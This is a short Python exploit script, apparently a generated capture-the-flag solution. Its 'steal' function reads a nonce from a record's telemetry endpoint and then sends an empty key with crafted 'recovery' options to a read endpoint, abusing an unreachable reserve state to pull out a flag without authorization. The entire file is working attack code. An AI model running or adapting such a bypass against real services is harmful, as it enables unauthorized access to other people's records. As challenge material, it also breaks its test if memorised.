#!/usr/bin/env python3
"""Generation 11: zero-cost sentinel for an unreachable tariff-DP reserve."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(root + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    # A one-step charger from level zero cannot reach levels 2, 3, or 4.
    options = {"recovery_mode": "reserve", "recovery_horizon": 1,
               "recovery_target": nonce % 3 + 2}
    request = urllib.request.Request(root + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
